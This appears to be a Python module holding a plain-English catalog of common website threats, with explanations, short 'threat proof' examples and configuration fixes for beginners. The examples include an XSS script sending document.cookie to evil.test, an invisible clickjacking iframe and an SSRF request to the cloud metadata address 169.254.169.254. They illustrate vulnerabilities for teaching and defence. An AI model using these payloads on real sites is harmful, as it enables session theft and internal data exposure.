"""Simple-English Website Threat Study Lab and Common Threats catalog.

Designed to help beginners understand website security findings in plain English
with concrete harmless Threat Proof examples, clear Fixes, and an extensible
section for studying new and emerging common threats.
"""
from __future__ import annotations

from typing import Any


WEBSITE_THREAT_MODULES: list[dict[str, Any]] = [
    {
        "id": "threat-missing-csp",
        "name": "Missing Content-Security-Policy (Script Injection / XSS Risk)",
        "category": "Website Headers",
        "severity": "Medium",
        "is_emerging": False,
        "cwe_id": "CWE-79 / CWE-693",
        "owasp_category": "A03:2021 Injection / A05:2021 Security Misconfiguration",
        "related_rules": ["WEB-HDR-01", "WEB-CSP-01", "WEB-CSP-02", "WEB-CSP-03", "WEB-CSP-04"],
        "simple_description": (
            "Think of Content-Security-Policy (CSP) as a guest list for scripts on your webpage. "
            "Without a CSP header, the browser trusts and runs almost any JavaScript that ends up on the page—"
            "even if an attacker sneaks a malicious script inside a comment or URL parameter (Cross-Site Scripting)."
        ),
        "advanced_technical": (
            "Without a restrictive script-src/default-src policy, reflected or stored DOM sinks execute with full "
            "origin privileges, enabling cookie/token theft, unauthorized actions, and DOM defacement. Weak policies "
            "containing 'unsafe-inline', 'unsafe-eval', or wildcards (*) bypass protection."
        ),
        "threat_proof": (
            "VULNERABLE HTTP RESPONSE (no guest list):\n"
            "  HTTP/1.1 200 OK\n"
            "  Content-Type: text/html\n"
            "  # Missing Content-Security-Policy header!\n"
            "  # Browser runs: <script>fetch('https://evil.test/?c='+document.cookie)</script>\n\n"
            "SAFE RESPONSE PROOF (blocked by browser):\n"
            "  Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-rAnd0m'; object-src 'none'; base-uri 'self'"
        ),
        "fix_summary": (
            "Tell the browser to only run scripts from your own website (or scripts stamped with a unique random nonce) "
            "by adding a Content-Security-Policy response header."
        ),
        "fix_snippet": (
            "# Nginx\n"
            "add_header Content-Security-Policy \"default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'self'\" always;\n\n"
            "# FastAPI middleware\n"
            "response.headers[\"Content-Security-Policy\"] = \"default-src 'self'; object-src 'none'; base-uri 'self'\""
        ),
    },
    {
        "id": "threat-no-https-hsts",
        "name": "Missing HTTPS or HSTS (Traffic Snooping & Downgrade)",
        "category": "Transport & TLS",
        "severity": "High",
        "is_emerging": False,
        "cwe_id": "CWE-319 / CWE-523",
        "owasp_category": "A02:2021 Cryptographic Failures",
        "related_rules": ["WEB-TLS-01", "WEB-HDR-02", "WEB-TLS-02", "WEB-TLS-03", "WEB-TLS-04"],
        "simple_description": (
            "HTTP sends passwords and pages like an open postcard that anyone on the same Wi-Fi can read or alter. "
            "HTTPS puts everything in a locked envelope. HSTS (Strict-Transport-Security) tells browsers: "
            "'Remember to ONLY use the locked HTTPS envelope for this website for an entire year—never fall back to HTTP.'"
        ),
        "advanced_technical": (
            "Without HSTS, a visitor's initial plain-HTTP request (for instance typing example.com without https://) "
            "can be intercepted via SSL stripping before the 301 redirect to HTTPS occurs. Preload requires "
            "max-age >= 31536000, includeSubDomains, and preload tokens."
        ),
        "threat_proof": (
            "VULNERABLE PROOF:\n"
            "  GET http://example.com/login  ->  200 OK (cleartext traffic on public Wi-Fi)\n"
            "  OR HTTPS response missing Strict-Transport-Security header.\n\n"
            "SAFE RESPONSE PROOF:\n"
            "  Strict-Transport-Security: max-age=31536000; includeSubDomains; preload"
        ),
        "fix_summary": (
            "Serve your site exclusively over HTTPS with a valid TLS 1.2/1.3 certificate, redirect all HTTP requests to HTTPS, "
            "and send the Strict-Transport-Security header."
        ),
        "fix_snippet": (
            "# Nginx HTTPS + HSTS\n"
            "add_header Strict-Transport-Security \"max-age=31536000; includeSubDomains; preload\" always;"
        ),
    },
    {
        "id": "threat-insecure-cookies",
        "name": "Insecure Session Cookies (Account Takeover Risk)",
        "category": "Session & Privacy",
        "severity": "Medium",
        "is_emerging": False,
        "cwe_id": "CWE-614 / CWE-1004 / CWE-1275",
        "owasp_category": "A07:2021 Identification and Authentication Failures",
        "related_rules": ["WEB-COOKIE-01"],
        "simple_description": (
            "After you log in, websites give your browser a cookie like a VIP wristband so you stay signed in. "
            "If that cookie is missing 'Secure' (only send over HTTPS), 'HttpOnly' (hide from JavaScript), or 'SameSite' "
            "(block sneaky cross-site requests), attackers have an easier time stealing or misusing your wristband."
        ),
        "advanced_technical": (
            "Cookies lacking HttpOnly can be exfiltrated via document.cookie if any XSS exists. Missing Secure allows "
            "accidental transmission over plain HTTP. Missing SameSite leaves state-changing endpoints more exposed to CSRF."
        ),
        "threat_proof": (
            "VULNERABLE COOKIE PROOF:\n"
            "  Set-Cookie: session_id=abc123; Path=/\n"
            "  (Readable by JS via document.cookie, sent over HTTP, sent on cross-site forms)\n\n"
            "SAFE COOKIE PROOF:\n"
            "  Set-Cookie: session_id=abc123; Path=/; Secure; HttpOnly; SameSite=Lax"
        ),
        "fix_summary": (
            "Always turn on Secure, HttpOnly, and SameSite=Lax (or Strict) when setting login or session cookies."
        ),
        "fix_snippet": (
            "# FastAPI\n"
            "response.set_cookie(\"session_id\", token, httponly=True, secure=True, samesite=\"lax\")\n\n"
            "# Express\n"
            "res.cookie(\"session_id\", token, { httpOnly: true, secure: true, sameSite: \"lax\" });"
        ),
    },
    {
        "id": "threat-clickjacking",
        "name": "Clickjacking (Hidden Invisible Frame Trap)",
        "category": "Website Headers",
        "severity": "Medium",
        "is_emerging": False,
        "cwe_id": "CWE-1021",
        "owasp_category": "A04:2021 Insecure Design",
        "related_rules": ["WEB-HDR-04"],
        "simple_description": (
            "Without frame protection, another website can load your page inside an invisible window (iframe) and place "
            "a fake 'Claim Prize' button directly over your real 'Delete Account' or 'Transfer Money' button—tricking "
            "visitors into clicking something they never meant to click."
        ),
        "advanced_technical": (
            "Lack of X-Frame-Options (DENY/SAMEORIGIN) and CSP frame-ancestors allows third-party origins to embed the "
            "application in nested browsing contexts and overlay deceptive UI elements."
        ),
        "threat_proof": (
            "VULNERABLE PROOF:\n"
            "  Response lacks both X-Frame-Options and CSP frame-ancestors.\n"
            "  Attacker page embeds: <iframe src=\"https://your-site.test/settings\" style=\"opacity:0\"></iframe>\n\n"
            "SAFE RESPONSE PROOF:\n"
            "  X-Frame-Options: DENY\n"
            "  Content-Security-Policy: frame-ancestors 'none'"
        ),
        "fix_summary": (
            "Add X-Frame-Options: DENY (or SAMEORIGIN) and CSP frame-ancestors so unknown websites cannot embed your pages."
        ),
        "fix_snippet": (
            "# Nginx\n"
            "add_header X-Frame-Options \"SAMEORIGIN\" always;\n"
            "add_header Content-Security-Policy \"frame-ancestors 'self'\" always;"
        ),
    },
    {
        "id": "threat-mixed-content-sri",
        "name": "Mixed Content & Unverified Third-Party Scripts",
        "category": "Supply Chain & Privacy",
        "severity": "High",
        "is_emerging": False,
        "cwe_id": "CWE-311 / CWE-353 / CWE-829",
        "owasp_category": "A08:2021 Software and Data Integrity Failures",
        "related_rules": ["WEB-PRIV-01", "WEB-PRIV-02", "WEB-PRIV-03"],
        "simple_description": (
            "Even if your website uses HTTPS, loading a script or stylesheet over plain HTTP leaves a side door wide open "
            "for tampering. Also, loading external scripts from CDNs without a digital fingerprint check (Subresource Integrity) "
            "means if that CDN is ever hacked, your site blindly runs the altered script."
        ),
        "advanced_technical": (
            "Active mixed content (http:// scripts/CSS/iframes on https:// pages) allows active MITM code injection. "
            "External scripts lacking integrity=\"sha384-...\" and crossorigin=\"anonymous\" trust upstream CDNs implicitly."
        ),
        "threat_proof": (
            "VULNERABLE HTML PROOF:\n"
            "  <script src=\"http://cdn.example.net/widget.js\"></script>   <!-- Plain HTTP on HTTPS page! -->\n"
            "  <script src=\"https://cdn.jsdelivr.net/npm/lib@1.0/min.js\"></script>  <!-- No integrity hash -->\n\n"
            "SAFE HTML PROOF:\n"
            "  <script src=\"https://cdn.jsdelivr.net/npm/lib@1.0/min.js\"\n"
            "          integrity=\"sha384-<base64-hash>\" crossorigin=\"anonymous\"></script>"
        ),
        "fix_summary": (
            "Switch every embedded script, image, stylesheet, and form URL to HTTPS, and add SRI integrity hashes to external scripts."
        ),
        "fix_snippet": (
            "<script src=\"https://cdn.example.com/lib-v1.2.3.min.js\"\n"
            "        integrity=\"sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8w\"\n"
            "        crossorigin=\"anonymous\"></script>"
        ),
    },
    {
        "id": "threat-email-spoofing",
        "name": "Missing Email Spoofing Guards (SPF & DMARC)",
        "category": "Email & Domain",
        "severity": "Medium",
        "is_emerging": False,
        "cwe_id": "CWE-290 / CWE-346",
        "owasp_category": "A05:2021 Security Misconfiguration",
        "related_rules": ["WEB-MAIL-01", "WEB-MAIL-02", "WEB-MAIL-03", "WEB-MAIL-04", "WEB-DNS-01"],
        "simple_description": (
            "Without SPF and DMARC records on your domain's DNS, scammers can send fake phishing emails pretending to be "
            "'support@your-domain.com'. SPF lists which servers are allowed to send mail for you; DMARC tells receiving "
            "inboxes to block fakes."
        ),
        "advanced_technical": (
            "SPF (v=spf1) restricts authorized sending IP ranges (within RFC 7208's 10-DNS-lookup limit). DMARC at "
            "_dmarc.<domain> binds SPF/DKIM alignment to the From: header and enforces p=quarantine or p=reject."
        ),
        "threat_proof": (
            "VULNERABLE DNS PROOF:\n"
            "  MX: 10 mail.example.com (domain handles email)\n"
            "  TXT (SPF): none found\n"
            "  TXT (_dmarc): none found\n\n"
            "SAFE DNS PROOF:\n"
            "  example.com       TXT  \"v=spf1 include:_spf.yourmail.com -all\"\n"
            "  _dmarc.example.com TXT \"v=DMARC1; p=reject; rua=mailto:dmarc@example.com\""
        ),
        "fix_summary": (
            "Publish an SPF TXT record for your real email providers and add a _dmarc TXT record (start with p=none to monitor, then tighten to p=reject)."
        ),
        "fix_snippet": (
            "TXT @      \"v=spf1 include:_spf.google.com ~all\"\n"
            "TXT _dmarc \"v=DMARC1; p=quarantine; rua=mailto:security@yourdomain.com\""
        ),
    },
    {
        "id": "threat-info-disclosure",
        "name": "Server & Framework Version Disclosure + Missing security.txt",
        "category": "Information Hygiene",
        "severity": "Low",
        "is_emerging": False,
        "cwe_id": "CWE-200 / CWE-497",
        "owasp_category": "A05:2021 Security Misconfiguration",
        "related_rules": ["WEB-DISC-01", "WEB-DISC-02", "WEB-HDR-03", "WEB-HDR-05", "WEB-SURF-01"],
        "simple_description": (
            "Verbose headers like 'Server: Apache/2.4.49' or 'X-Powered-By: Express' hand attackers a blueprint of what "
            "software and version your server runs so they know which known CVEs to look up. Meanwhile, publishing "
            "/.well-known/security.txt gives friendly researchers a clear address to report bugs safely."
        ),
        "advanced_technical": (
            "Banner leakage accelerates automated CVE targeting. Combining server header minimization with "
            "X-Content-Type-Options: nosniff, Referrer-Policy, and RFC 9116 security.txt improves operational hygiene."
        ),
        "threat_proof": (
            "VULNERABLE PROOF:\n"
            "  Server: nginx/1.18.0 (Ubuntu)\n"
            "  X-Powered-By: PHP/7.4.3\n"
            "  GET /.well-known/security.txt -> 404 Not Found\n\n"
            "SAFE PROOF:\n"
            "  X-Content-Type-Options: nosniff\n"
            "  Referrer-Policy: strict-origin-when-cross-origin\n"
            "  /.well-known/security.txt -> Contact: mailto:security@yourdomain.com"
        ),
        "fix_summary": (
            "Turn off detailed Server / X-Powered-By banners, add X-Content-Type-Options: nosniff, and publish a short security.txt contact file."
        ),
        "fix_snippet": (
            "# Express\n"
            "app.disable(\"x-powered-by\");\n\n"
            "# Nginx\n"
            "server_tokens off;\n"
            "add_header X-Content-Type-Options \"nosniff\" always;"
        ),
    },
    # --- Emerging & Common Threats Study Section (Future Scope Built-in) ---
    {
        "id": "threat-emerging-cors-api",
        "name": "Overly Permissive CORS & Broken API Access Control",
        "category": "Common & Emerging Threats",
        "severity": "High",
        "is_emerging": True,
        "cwe_id": "CWE-942 / CWE-639",
        "owasp_category": "OWASP API1:2023 BOLA & CORS Misconfiguration",
        "related_rules": [],
        "simple_description": (
            "CORS decides which external websites are allowed to read responses from your API using a logged-in user's browser. "
            "If your API blindly echoes any Origin or uses wildcard '*' alongside credentials, an unrelated malicious website "
            "can read private user data behind the scenes."
        ),
        "advanced_technical": (
            "Combining Access-Control-Allow-Credentials: true with reflected Origin headers lets arbitrary origins perform "
            "authenticated cross-origin reads. Always validate origins against an exact allowlist."
        ),
        "threat_proof": (
            "VULNERABLE PROOF:\n"
            "  Request Origin: https://evil.example\n"
            "  Response: Access-Control-Allow-Origin: https://evil.example\n"
            "            Access-Control-Allow-Credentials: true\n\n"
            "SAFE PROOF:\n"
            "  Access-Control-Allow-Origin: https://app.yourdomain.com"
        ),
        "fix_summary": (
            "Only allow your own trusted frontend domain(s) in CORS settings—never reflect untrusted Origin headers."
        ),
        "fix_snippet": (
            "# FastAPI strict allowlist\n"
            "app.add_middleware(CORSMiddleware, allow_origins=[\"https://app.yourdomain.com\"], allow_credentials=False)"
        ),
    },
    {
        "id": "threat-emerging-ssrf",
        "name": "Server-Side Request Forgery (SSRF) on URL Fetchers",
        "category": "Common & Emerging Threats",
        "severity": "Critical",
        "is_emerging": True,
        "cwe_id": "CWE-918",
        "owasp_category": "A10:2021 Server-Side Request Forgery (SSRF)",
        "related_rules": [],
        "simple_description": (
            "Whenever a website asks for a URL (like a webhook, avatar importer, or link previewer), an attacker might pass "
            "'http://127.0.0.1:8080/admin' or a cloud metadata IP like 'http://169.254.169.254' to trick the server into "
            "reading its own private internal network."
        ),
        "advanced_technical": (
            "Unvalidated server-side HTTP clients can pivot into loopback services, private RFC1918 subnets, or cloud "
            "instance metadata services (IMDS). Defend by resolving DNS prior to request and rejecting non-global IPs, "
            "as well as disabling automatic redirects to unvalidated hosts."
        ),
        "threat_proof": (
            "VULNERABLE PROOF:\n"
            "  POST /api/preview { \"url\": \"http://169.254.169.254/latest/meta-data/\" }\n"
            "  -> Server fetches internal cloud metadata!\n\n"
            "SAFE PROOF (Hackend SSRF Guard):\n"
            "  HTTP 400: \"Target resolves to a non-public IP address\""
        ),
        "fix_summary": (
            "Check that every user-supplied URL uses http/https, resolves only to public global IPs, and blocks redirects to internal addresses."
        ),
        "fix_snippet": (
            "# Python public-IP check\n"
            "ip = ipaddress.ip_address(resolved_ip)\n"
            "if not ip.is_global:\n"
            "    raise ValueError(\"Private and loopback targets are blocked\")"
        ),
    },
    {
        "id": "threat-emerging-ai-supply-chain",
        "name": "AI Supply-Chain & Pickle Model Deserialization Risk",
        "category": "Common & Emerging Threats",
        "severity": "Critical",
        "is_emerging": True,
        "cwe_id": "CWE-502 / OWASP LLM03",
        "owasp_category": "OWASP LLM Top 10: Supply Chain & Model Serialization",
        "related_rules": ["VULN-PICKLE-01", "VULN-YAML-01"],
        "simple_description": (
            "Old AI model formats like PyTorch '.bin', '.pt', or Python 'pickle' files don't just hold numbers—they can "
            "contain hidden Python instructions that run automatically the moment you load the file. Safer modern formats "
            "like GGUF and Safetensors store weights as pure data with no executable code."
        ),
        "advanced_technical": (
            "Python's pickle VM executes __reduce__ callables during deserialization, allowing arbitrary OS command execution "
            "from untrusted model checkpoints or trust_remote_code=True repository scripts. Prefer GGUF or .safetensors."
        ),
        "threat_proof": (
            "RISKY MODEL PROOF:\n"
            "  Repository contains: pytorch_model.bin (pickle format) + custom modeling_chat.py\n"
            "  Loading with torch.load() without weights_only=True executes embedded pickle opcodes.\n\n"
            "SAFE MODEL PROOF:\n"
            "  Repository uses: model-Q4_K_M.gguf or model.safetensors (data-only tensor container)"
        ),
        "fix_summary": (
            "Prefer GGUF or Safetensors models from verified authors, inspect repository file lists before downloading, and avoid trust_remote_code on unvetted repos."
        ),
        "fix_snippet": (
            "# Prefer GGUF with Ollama or Safetensors:\n"
            "ollama run hf.co/Qwen/Qwen2.5-Coder-3B-Instruct-GGUF"
        ),
    },
]


def build_threat_proof_lookup() -> dict[str, str]:
    """Map scanner rule_ids to threat_id so findings link directly to the Threat Study Lab."""
    mapping: dict[str, str] = {}
    for item in WEBSITE_THREAT_MODULES:
        for rid in item.get("related_rules", []):
            mapping[rid] = item["id"]
    return mapping
